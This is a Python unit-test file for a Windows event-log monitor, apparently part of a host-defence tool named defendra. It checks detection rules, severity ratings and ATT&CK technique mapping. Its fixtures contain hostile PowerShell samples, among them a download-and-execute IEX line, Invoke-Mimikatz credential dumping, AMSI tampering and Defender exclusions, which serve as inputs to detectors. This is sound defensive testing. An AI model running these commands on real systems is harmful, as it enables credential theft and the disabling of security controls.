import os
import sys
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import attack, winevents as W

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def event(eid, channel="Security", provider="Microsoft-Windows-Security-Auditing", record="1", data=None, userdata=None):
    body = ""
    if data:
        body = "<EventData>" + "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in data.items()) + "</EventData>"
    if userdata:
        body = "<UserData><LogFileCleared xmlns='http://schemas.microsoft.com/win/2004/08/events/eventlog'>" + \
               "".join(f"<{k}>{v}</{k}>" for k, v in userdata.items()) + "</LogFileCleared></UserData>"
    return (f"<Event xmlns='{NS}'><System><Provider Name='{provider}'/><EventID>{eid}</EventID><EventRecordID>{record}</EventRecordID>"
            f"<Channel>{channel}</Channel><Computer>PC</Computer></System>{body}</Event>")


def ev(*a, **k):
    out = W.parse_events(event(*a, **k))
    assert len(out) == 1
    return out[0]


class FakeAlerts:
    def __init__(self):
        self.emitted = []

    def emit(self, a):
        self.emitted.append(a)


class ParseTests(unittest.TestCase):
    def test_multiple_events_without_root_and_declaration(self):
        xml = event(4720, record="5", data={"TargetUserName": "x"}) + "\n" + event(4720, record="6", data={"TargetUserName": "y"})
        got = W.parse_events("<?xml version='1.0'?>" + xml)
        self.assertEqual([(e["record"], e["data"]["TargetUserName"]) for e in got], [("5", "x"), ("6", "y")])

    def test_userdata_fields_flattened(self):
        e = ev(1102, userdata={"SubjectUserName": "bob", "SubjectDomainName": "PC"}, provider="Microsoft-Windows-Eventlog")
        self.assertEqual(e["data"]["SubjectUserName"], "bob")

    def test_garbage_is_safe(self):
        for t in ("", "not xml", "<Event>", "<Event xmlns='x'><System/></Event>", event("abc")):
            self.assertEqual(W.parse_events(t), [])

    def test_entities_are_not_expanded(self):
        bomb = "<?xml version='1.0'?><!DOCTYPE x [<!ENTITY a 'aaaa'>]>" + event(4720, data={"TargetUserName": "&a;"})
        self.assertEqual(W.parse_events(bomb), [])                     # a DOCTYPE inside the wrapper is a parse error: refused


class EvaluateTests(unittest.TestCase):
    def one(self, *a, **k):
        return W.evaluate(ev(*a, **k))

    def test_log_cleared(self):
        r = self.one(1102, provider="Microsoft-Windows-Eventlog", userdata={"SubjectUserName": "bob", "SubjectDomainName": "PC"})
        self.assertEqual(r[0][:3], ("CRITICAL", "Security event log cleared", "Cleared by PC\\bob"))
        r = self.one(104, channel="System", provider="Microsoft-Windows-Eventlog", userdata={"SubjectUserName": "bob"})
        self.assertEqual(r[0][:2], ("HIGH", "System event log cleared"))
        self.assertEqual(self.one(104, channel="System", provider="SomethingElse"), [])

    def test_user_created_and_admin_group(self):
        self.assertEqual(self.one(4720, data={"TargetUserName": "svc", "SubjectUserName": "bob"})[0][:2], ("MEDIUM", "User account created"))
        r = self.one(4732, data={"TargetSid": "S-1-5-32-544", "MemberName": "CN=svc", "SubjectUserName": "bob"})
        self.assertEqual(r[0][:2], ("HIGH", "User added to Administrators group"))
        self.assertEqual(self.one(4732, data={"TargetSid": "S-1-5-32-545", "TargetUserName": "Users"}), [])
        self.assertEqual(len(self.one(4732, data={"TargetUserName": "Administrators"})), 1)

    def test_service_install_rating(self):
        calm = self.one(7045, channel="System", provider="Service Control Manager",
                        data={"ServiceName": "Updater", "ImagePath": "C:\\Program Files\\App\\svc.exe"})
        self.assertEqual(calm[0][:2], ("MEDIUM", "Service installed: Updater"))
        for img in ("C:\\Users\\bob\\AppData\\Local\\Temp\\x.exe", "cmd.exe /c start x", "powershell -enc AAAA", "%COMSPEC% /c calc"):
            r = self.one(7045, channel="System", data={"ServiceName": "S", "ImagePath": img})
            self.assertEqual(r[0][0], "HIGH", img)
        r = self.one(4697, data={"ServiceName": "S", "ServiceFileName": "C:\\ProgramData\\a.exe"})
        self.assertEqual(r[0][0], "HIGH")

    def test_scheduled_task(self):
        task = "&lt;Exec&gt;&lt;Command&gt;powershell.exe&lt;/Command&gt;&lt;Arguments&gt;-enc AAAA&lt;/Arguments&gt;&lt;/Exec&gt;"
        # wevtutil escapes the embedded XML; ElementTree unescapes it for us
        r = self.one(4698, data={"TaskName": "\\Evil", "TaskContent": task, "SubjectUserName": "bob"})
        self.assertEqual(r[0][0], "HIGH")
        self.assertIn("Scheduled task created (Windows event): \\Evil", r[0][1])
        calm = self.one(4698, data={"TaskName": "\\Backup", "TaskContent": "&lt;Command&gt;C:\\Tools\\backup.exe&lt;/Command&gt;"})
        self.assertEqual(calm[0][0], "MEDIUM")

    def test_rdp_logon_only_type10_public(self):
        d = {"LogonType": "10", "IpAddress": "8.8.4.4", "TargetUserName": "bob"}
        self.assertEqual(self.one(4624, data=d)[0][:2], ("MEDIUM", "Remote Desktop logon from a public IP"))
        self.assertEqual(self.one(4624, data={**d, "IpAddress": "192.168.1.5"}), [])
        self.assertEqual(self.one(4624, data={**d, "LogonType": "3"}), [])
        self.assertEqual(self.one(4624, data={**d, "IpAddress": "-"}), [])

    def test_audit_policy(self):
        self.assertEqual(self.one(4719, data={"SubjectUserName": "bob"})[0][:2], ("HIGH", "Audit policy changed"))

    def test_defender_exclusion(self):
        ch, pv = W.DEFENDER, "Microsoft-Windows-Windows Defender"
        r = self.one(5007, channel=ch, provider=pv, data={"Old Value": "", "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\x = 0x0"})
        self.assertEqual(r[0][:2], ("HIGH", "Defender exclusion added or changed"))
        self.assertEqual(self.one(5007, channel=ch, provider=pv, data={"New Value": "HKLM\\...\\Real-Time Protection\\Foo = 0x1"}), [])

    def test_powershell_script_blocks(self):
        def sb(text):
            return self.one(4104, channel=W.POWERSHELL, provider="Microsoft-Windows-PowerShell", data={"ScriptBlockText": text})
        self.assertEqual(sb("Invoke-Mimikatz -DumpCreds")[0][0], "CRITICAL")
        self.assertEqual(sb("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')")[0][1], "PowerShell script block tampers with AMSI")
        self.assertEqual(sb("Add-MpPreference -ExclusionPath C:\\x")[0][1], "PowerShell script block weakens Defender")
        self.assertEqual(sb("IEX (New-Object Net.WebClient).DownloadString('http://x/a')")[0][1], "PowerShell script block downloads and runs code")
        self.assertEqual(sb("Get-ChildItem C:\\ | Sort-Object Length"), [])
        self.assertEqual(sb("Get-MpPreference"), [])

    def test_unknown_events_ignored(self):
        self.assertEqual(self.one(4688, data={"NewProcessName": "x"}), [])


class AttackTests(unittest.TestCase):
    def test_titles_map_to_techniques(self):
        cases = {"Security event log cleared": "T1070.001", "System event log cleared": "T1070.001", "Audit policy changed": "T1562.002",
                 "User account created": "T1136.001", "User added to Administrators group": "T1098",
                 "Service installed: Foo": "T1543.003", "Scheduled task created (Windows event): \\x": "T1053.005",
                 "Remote Desktop logon from a public IP": "T1021.001", "Defender exclusion added or changed": "T1562.001",
                 "PowerShell script block tampers with AMSI": "T1562.001", "PowerShell script block loads a credential-dumping tool": "T1003",
                 "PowerShell script block downloads and runs code": "T1059.001"}
        for title, tid in cases.items():
            self.assertEqual(attack.technique_for(title), tid, title)


class MonitorTests(unittest.TestCase):
    def mon(self, outputs):
        """outputs: {channel: (code, xml, err)} or callable"""
        fa = FakeAlerts()
        calls = []

        def runner(channel, query):
            calls.append((channel, query))
            return outputs(channel) if callable(outputs) else outputs.get(channel, (0, "", ""))
        m = W.WinEventMonitor({"winevent_poll_seconds": 15}, fa, runner=runner)
        return m, fa, calls

    def test_first_poll_is_baseline_then_new_events_alert_once(self):
        old = event(4720, record="1", data={"TargetUserName": "old"})
        state = {"x": old}
        m, fa, _ = self.mon(lambda ch: (0, state["x"], "") if ch == "Security" else (0, "", ""))
        m.check_once()
        self.assertEqual(fa.emitted, [])                                  # existing events are remembered, not alerted
        state["x"] = old + event(4720, record="2", data={"TargetUserName": "new"})
        m.check_once()
        m.check_once()                                                    # overlapping window returns it again: no duplicate
        self.assertEqual([a.title for a in fa.emitted], ["User account created"])
        self.assertEqual(fa.emitted[0].source, "WINEVENT")
        self.assertIn("new", fa.emitted[0].detail)

    def test_query_covers_all_channels_and_ids(self):
        m, _, calls = self.mon({})
        m.check_once()
        self.assertEqual({c for c, _ in calls}, set(W.CHANNEL_IDS))
        q = dict(calls)[W.SECURITY]
        for i in (1102, 4624, 4698):
            self.assertIn(f"EventID={i}", q)
        self.assertIn("timediff(@SystemTime) <= 50000", q)

    def test_access_denied_is_reported_not_silent(self):
        m, _, _ = self.mon({"Security": (5, "", "Access is denied.")})
        m.check_once()
        self.assertIn("Security", m.limited)
        self.assertIn("administrator", m.limited)
        m._run = lambda ch, q: (0, "", "")                                 # access granted later: warning clears
        m.check_once()
        self.assertIsNone(m.limited)

    def test_missing_channel_is_not_an_error(self):
        m, _, _ = self.mon({W.POWERSHELL: (15007, "", "The specified channel could not be found.")})
        m.check_once()
        self.assertIsNone(m.limited)

    def test_other_failures_are_reported(self):
        m, _, _ = self.mon({"System": (1, "", "boom")})
        m.check_once()
        self.assertIn("System", m.limited)

    def test_runner_exceptions_do_not_kill_the_loop(self):
        def bad(ch, q):
            raise OSError("no wevtutil")
        m = W.WinEventMonitor({}, FakeAlerts(), runner=bad)
        m.check_once()
        self.assertIn("wevtutil failed", m.limited)

    def test_not_windows_reports_cleanly(self):
        m = W.WinEventMonitor({}, FakeAlerts())
        with mock.patch.object(W.config, "IS_WINDOWS", False):
            import threading
            t = threading.Thread(target=m.run, daemon=True)
            t.start()
            m.stop()
            t.join(2)
        self.assertEqual(m.limited, "Windows only")

    def test_engine_registers_module_only_on_windows(self):
        import tempfile
        from pathlib import Path
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as t:
            d = Path(t)
            with mock.patch("defendra.config.DATA_DIR", d), mock.patch("defendra.config.DB_PATH", d / "x.db"), \
                    mock.patch("defendra.config.CONFIG_PATH", d / "c.json"), mock.patch("defendra.config.QUARANTINE_DIR", d / "q"), \
                    mock.patch("defendra.audit.config.DATA_DIR", d):
                from defendra.engine import DefendraEngine
                if not W.config.IS_WINDOWS:
                    self.assertNotIn("WINEVENT", DefendraEngine()._modules)
                with mock.patch("defendra.config.IS_WINDOWS", True), mock.patch("defendra.engine.build_integrations", return_value=({}, [])):
                    self.assertIn("WINEVENT", DefendraEngine()._modules)


if __name__ == "__main__":
    unittest.main()
